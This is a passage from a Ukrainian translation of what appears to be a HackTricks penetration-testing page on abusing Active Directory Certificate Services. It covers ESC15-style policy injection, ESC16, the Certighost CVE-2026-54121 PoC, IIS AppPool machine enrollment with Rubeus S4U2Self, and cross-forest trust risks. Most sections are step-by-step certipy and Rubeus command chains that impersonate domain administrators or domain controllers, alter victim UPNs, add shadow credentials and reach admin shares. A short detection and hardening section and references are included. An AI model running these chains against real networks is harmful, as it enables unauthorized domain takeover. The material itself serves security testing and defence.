certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Сценарій A: пряме видання себе за іншу особу через Schannel

**Крок 1. Запросити сертифікат, додавши політику застосунку «Автентифікація клієнта» та UPN цільового облікового запису.** Зловмисник `attacker@corp.local` націлюється на `administrator@corp.local`, використовуючи шаблон V1 «WebServer» (який дозволяє заявнику вказувати суб’єкт).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: вразливий шаблон V1 із параметром «Заявник указує суб’єкт».
- `-application-policies 'Client Authentication'`: додає OID `1.3.6.1.5.5.7.3.2` до розширення політик застосунків у CSR.
- `-upn 'administrator@corp.local'`: задає UPN у SAN для видання себе за іншу особу.

**Крок 2. Автентифікуватися через Schannel (LDAPS), використовуючи отриманий сертифікат.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Сценарій B: Імперсонування через PKINIT/Kerberos із використанням зловживання агентом реєстрації

**Крок 1: Запросіть сертифікат із шаблону V1 (із параметром «Суб’єкт надається заявником»), додавши політику застосування «Агент запиту сертифіката».** Цей сертифікат потрібен зловмиснику (`attacker@corp.local`), щоб стати агентом реєстрації. Тут для власного облікового запису зловмисника не вказано UPN, оскільки мета — отримати можливості агента.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: додає OID `1.3.6.1.4.1.311.20.2.1`.

**Крок 2: Використайте сертифікат «агента», щоб запросити сертифікат від імені привілейованого користувача — цілі.** Це крок, подібний до ESC3: як сертифікат агента використовується сертифікат із кроку 1.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Крок 3: Автентифікуйтеся як привілейований користувач за допомогою сертифіката, виданого «від імені».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Розширення безпеки вимкнено на ЦС (глобально) — ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Пояснення

**ESC16 (підвищення привілеїв через відсутність розширення szOID_NTDS_CA_SECURITY_EXT)** описує вимкнення розширення SID **szOID_NTDS_CA_SECURITY_EXT** на рівні всього ЦС. Це індикатор конфігурації, а не доказ того, що сертифікат може використовуватися для автентифікації як інший обліковий запис. Для імперсонування також потрібен контроль відповідних атрибутів облікового запису або зіставлення, шаблон автентифікації клієнта, доступний для реєстрації, і шлях зіставлення сертифіката, який приймає фактичний контролер домену або служба. KDC із виправленнями в режимі повного примусового застосування відхиляє сертифікати без розширення SID, якщо для них немає іншого надійного зіставлення; наведена нижче процедура Kerberos лише з UPN стосується старіших KDC або KDC у режимі сумісності, які й далі приймають ненадійне зіставлення. Див. [рекомендації Microsoft щодо зіставлення сертифікатів і застосування правил](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Також ознайомтеся з цією статтею, щоб дізнатися більше про відповідний принцип:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Зловживання

Наведений нижче історичний приклад Kerberos лише з UPN ґрунтується на [документації Certipy щодо ESC16](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Для цього потрібен KDC, який іще приймає результат ненадійного зіставлення; `StrongCertificateBindingEnforcement=1` більше не є підтримуваним способом обходу після оновлення безпеки Windows від 9 вересня 2025 року.<sup>[[14]](#references)</sup>

Щоб визначити, чи є середовище служб сертифікатів Active Directory (AD CS) вразливим до **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Крок 1: Зчитайте початковий UPN облікового запису жертви (необов’язково — для відновлення).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Крок 2: Змініть UPN облікового запису жертви на `sAMAccountName` цільового адміністратора.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Крок 3: (За потреби) Отримайте облікові дані облікового запису «жертви» (наприклад, за допомогою Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Крок 4: Запросіть сертифікат від імені користувача «жертви» за шаблоном автентифікації клієнта, на реєстрацію в якому має право цей обліковий запис (наприклад, «Користувач»), на ЦС із конфігурацією ESC16.** ЦС не додає до виданого сертифіката розширення безпеки SID, але це саме по собі не забезпечує придатного для використання зіставлення автентифікації. Задайте змінну середовища кешу облікових даних Kerberos (команда оболонки):

```bash
export KRB5CCNAME=victim.ccache
```

Потім запросіть сертифікат:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Крок 5: Поверніть UPN облікового запису «жертви».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Крок 6: На застарілому KDC або KDC у режимі сумісності, який приймає це слабке зіставлення, автентифікуйтеся як цільовий адміністратор.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Підміна ідентичності через callback-переслідування LDAP/LSA (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Пояснення

**Certighost** зловживає **шляхом переслідування запиту на реєстрацію в AD CS / callback** , де центр сертифікації довіряє переданим запитувачем атрибутам запиту для визначення ідентичності, яку слід указати у виданому сертифікаті. У загальнодоступному PoC сформований запит містить:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: контрольований зловмисником вузол/IP-адреса, до якої підключиться центр сертифікації
- **`rmd`**: **DNS-ім’я цільового контролера домену** , який потрібно видати за себе

Якщо центр сертифікації продовжить це переслідування, він підключиться до зловмисника через **SMB/LSA (`445`)** і **LDAP (`389`)**. Зловмисник використовує **справжній обліковий запис комп’ютера** (зазвичай створений завдяки типовому значенню **`ms-DS-MachineAccountQuota`**), щоб сеанс callback автентифікувався як чинний суб’єкт домену, але шахрайські служби повертають атрибути ідентичності **цільового контролера домену** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Якщо центр сертифікації **не прив’язує криптографічно повернуту ідентичність до автентифікованого суб’єкта callback**, він може видати сертифікат для **контролера домену** , хоча сеанс автентифікувався з використанням контрольованого зловмисником облікового запису комп’ютера. Це концептуально відрізняє вразливість від **Certifried**: замість переписування атрибутів AD, як-от `dNSHostName`, зловмисник **підмінює дані ідентичності під час визначення через callback центру сертифікації**.<sup>[[2]](#references)</sup>

**Корисні попередні умови:**

- Облікові дані домену з **низькими привілеями**
- Можливість **створити або повторно використати обліковий запис комп’ютера**
- Мережева доступність із боку **центру сертифікації** до контрольованих зловмисником **портів `389` і `445`**
- Вразливий / неоновлений шлях обробки запитів центру сертифікації (оновлення Microsoft від **14 липня 2026 року** додало **перевірку контролера домену для `cdc`** і **порівняння визначених SID**)

Отриманий **`.pfx`** можна використати для **PKINIT**, отримавши **`.ccache`** і, у сценарії опублікованого PoC, **NT-хеш цільового контролера домену**, чого зазвичай достатньо для **повної компрометації домену**.

### <span class="translation-source-anchor" id="abuse-9"></span>Зловживання

Загальнодоступний PoC автоматизує весь ланцюжок:<sup>[[1]](#references)</sup>

1. Створіть або повторно використайте контрольований зловмисником **обліковий запис комп’ютера**.
2. Запустіть **шахрайські слухачі LDAP і SMB/LSA** на портах `389` і `445`.
3. Надішліть запит на сертифікат, що містить контрольовані зловмисником атрибути **`cdc`** і цільові атрибути **`rmd`** .
4. Дозвольте ЦС автентифікуватися на шахрайських слухачах як контрольований обліковий запис комп’ютера, але на запити щодо ідентифікації відповідайте атрибутами **цільового контролера домену** .
5. Отримайте підписаний ЦС **сертифікат контролера домену**, а потім використайте його для **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Корисні прапорці PoC під час виконання:

- `--listener <ip>`: явно вибрати IP-адресу зворотного виклику, зазначену в `cdc`
- `--computer-name <NAME$>`: повторно використати наявний обліковий запис комп’ютера замість створення нового

**Оперативні примітки:**

- Для PoC потрібні права **root** , оскільки він прив’язується до **привілейованих портів** `389` і `445`.
- У разі успішної експлуатації локально зберігаються **`.pfx` контролера домену** та **`.ccache` Kerberos** .
- Оскільки сертифікат зіставляється з **обліковим записом контролера домену**, подальші дії можуть включати **автентифікацію Kerberos на основі сертифіката**, **DCSync** і повторне використання отриманого **NT-хешу облікового запису комп’ютера**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Реєстрація комп’ютера IIS AppPool із підвищенням до адміністратора того самого хоста

Пул IIS, що працює як `ApplicationPoolIdentity`, використовує **обліковий запис комп’ютера** свого хоста для вихідного доступу до мережевих ресурсів. Отже, виконання коду від імені `IIS AppPool\<POOL>` залишається низькопривілейованим у локальному маркері доступу, але може надіслати запит AD CS, який ЦС автентифікує як `HOST$`; це перехід вихідної ідентичності, а не уособлення маркера доступу чи локальне підвищення привілеїв у стилі Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Для цього ланцюжка потрібні приєднаний до домену хост IIS, доступний через RPC корпоративний ЦС, опублікований шаблон автентифікації комп’ютера, на реєстрацію за яким комп’ютер має права, підтримка PKINIT, а також доступність KDC/SMB. Спеціальна ідентичність пулу змінює вихідний суб’єкт, тому перш ніж вважати, що це `HOST$`, переконайтеся, що пул справді використовує `ApplicationPoolIdentity`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Реєстрація з ключем під контролем зловмисника

Згенеруйте пару ключів і CSR поза сервером IIS та збережіть закритий ключ. Надішліть із скомпрометованого робочого процесу **лише CSR** . [ASPX PoC Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) створює екземпляр `CertificateAuthority.Request`, встановлює `CertificateTemplate:Machine`, викликає `ICertRequest::Submit` і повертає виданий сертифікат. Використовуйте рядок конфігурації ЦС `CAHOST\CA-NAME`; звичайний шаблон `Machine` формує тему на основі AD, тому дані теми/SAN, надані запитувачем, не потрібні.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Об’єднайте повернений сертифікат із **відповідним збереженим ключем**. Команда `certutil -MergePFX machine_cert.cer machine_cert.pfx` працює лише тоді, коли Windows уже може пов’язати сертифікат із доступним закритим ключем; для окремих PEM-файлів явно створіть PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Використайте PFX для PKINIT і збережіть повернений TGT комп’ютера у форматі base64, а не впроваджуйте його одразу:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self і підміна служби на тому самому хості

S4U2Self дає змогу службі отримати квиток **для самої себе** , що містить дані авторизації іншого користувача. Маючи TGT комп’ютера, Rubeus може запросити цей квиток для привілейованого користувача, замінити ім’я служби у повернутому KRB-CRED на CIFS і впровадити його. Це локальний механізм «делегування самому собі»: для нього не потрібні S4U2Proxy або запис `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Підставлений квиток можна використовувати лише службам на **тому самому обліковому записі/ключі комп’ютера** (тут — CIFS на `HOST`). Це не багаторазовий квиток адміністратора для інших комп’ютерів домену. Крім того, продемонстрований результат — привілейований доступ до SMB/файлової системи від імені адміністратора; для отримання локального процесу `NT AUTHORITY\SYSTEM` потрібен окремий крок віддаленого виконання.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Виявлення та посилення захисту

- На CA зіставте події Certification Services **4886** (отримано запит) і **4887** (видано сертифікат), щоб виявляти неочікувані запити за шаблоном `Machine` від облікових записів серверів IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- На контролерах домену подія **4768** містить поля сертифіката, якщо використовується попередня автентифікація за сертифікатом; налаштуйте сповіщення про незвичні запити PKINIT на отримання TGT для облікових записів вебсерверів. Далі відстежуйте запити **4769** , пов’язані з привілейованою особою, від імені якої виконується імперсонація, і тим самим вузлом. Оскільки Rubeus переписує ім’я служби в KRB-CRED на стороні клієнта за допомогою `/altservice`, не вимагайте, щоб ім’я служби у події 4769 на контролері домену було `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Відстежуйте звернення `w3wp.exe` до кінцевих точок RPC CA, неочікуване створення файлів ASPX, доступ із автентифікацією Kerberos до адміністративних спільних ресурсів і дії зі збирання секретів. За можливості обмежте доступ рівня застосунків до RPC CA/KDC/SMB і вилучіть права на реєстрацію комп’ютерів або шаблони автентифікації комп’ютерів, які не є необхідними для роботи.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Компрометація лісів за допомогою сертифікатів: пояснення в пасивному стані

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Порушення довірчих відносин між лісами через компрометацію CA

Налаштування для **реєстрації між лісами** є відносно простим. Адміністратори **публікують у лісах облікових записів** **кореневий сертифікат CA** із лісу ресурсів, а сертифікати **корпоративних CA** із лісу ресурсів **додають до контейнерів `NTAuthCertificates` та AIA у кожному лісі облікових записів**. Уточнимо: така конфігурація надає **CA в лісі ресурсів повний контроль** над усіма іншими лісами, для яких вона керує інфраструктурою відкритих ключів. Якщо цю CA **скомпрометують зловмисники**, вони зможуть **підробити сертифікати** для всіх користувачів як у лісі ресурсів, так і в лісах облікових записів, порушивши тим самим межу безпеки лісу.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Права на реєстрацію, надані зовнішнім суб’єктам

У середовищах із кількома лісами слід уважно ставитися до корпоративних CA, які **публікують шаблони сертифікатів** , що надають **автентифікованим користувачам або зовнішнім суб’єктам** (користувачам/групам поза лісом, до якого належить корпоративна CA) **права на реєстрацію та редагування**.\
Після автентифікації через довірчі відносини AD додає SID **Authenticated Users** до токена користувача. Отже, якщо домен має корпоративну CA із шаблоном, який **надає автентифікованим користувачам права на реєстрацію**, користувач з іншого лісу потенційно може **зареєструватися за цим шаблоном**. Так само, якщо шаблон **явно надає права на реєстрацію зовнішньому суб’єкту**, це **створює міжлісові відносини контролю доступу**, завдяки яким суб’єкт з одного лісу може **зареєструватися за шаблоном з іншого лісу**.

Обидва сценарії призводять до **збільшення поверхні атаки** від одного лісу до іншого. Зловмисник може скористатися налаштуваннями шаблону сертифіката, щоб отримати додаткові привілеї в чужому домені.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Репозиторій PoC ani qfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n — технічний аналіз Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 — блог SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps — Certified Pre-Owned: зловживання службами сертифікатів Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak — Certipy 4.0: ESC9, ESC10, графічний інтерфейс BloodHound, нові методи автентифікації та запитів і багато іншого](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps — Shadow Credentials: зловживання зіставленням облікових записів за довірою до ключа для захоплення облікового запису](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy — історія про розширене використання ключів](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security — ретрансляція до служб сертифікатів AD через RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo — ESC12: доступ до оболонки CA ADCS за допомогою YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps — техніка зловживання ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps — техніка зловживання ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Вікі Certipy — підвищення привілеїв (ESC1–ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec — EKUwu: не просто черговий ESC у AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 — AD CS ESC16: неправильне налаштування та експлуатація](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark — повернення до теми «Delegate 2 Thyself»](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai — PoC реєстрації IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux — підвищення привілеїв з IIS AppPool через кінцеву точку RPC AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft — ідентичності пулів застосунків](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft — ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Специфікації Microsoft Open — S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL — команда pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Служби аудиту сертифікатів](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Подія 4768: запит на отримання квитка автентифікації Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Подія 4769: запит на отримання квитка служби Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – набір інструментів PowerShell для експлуатації AD CS](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
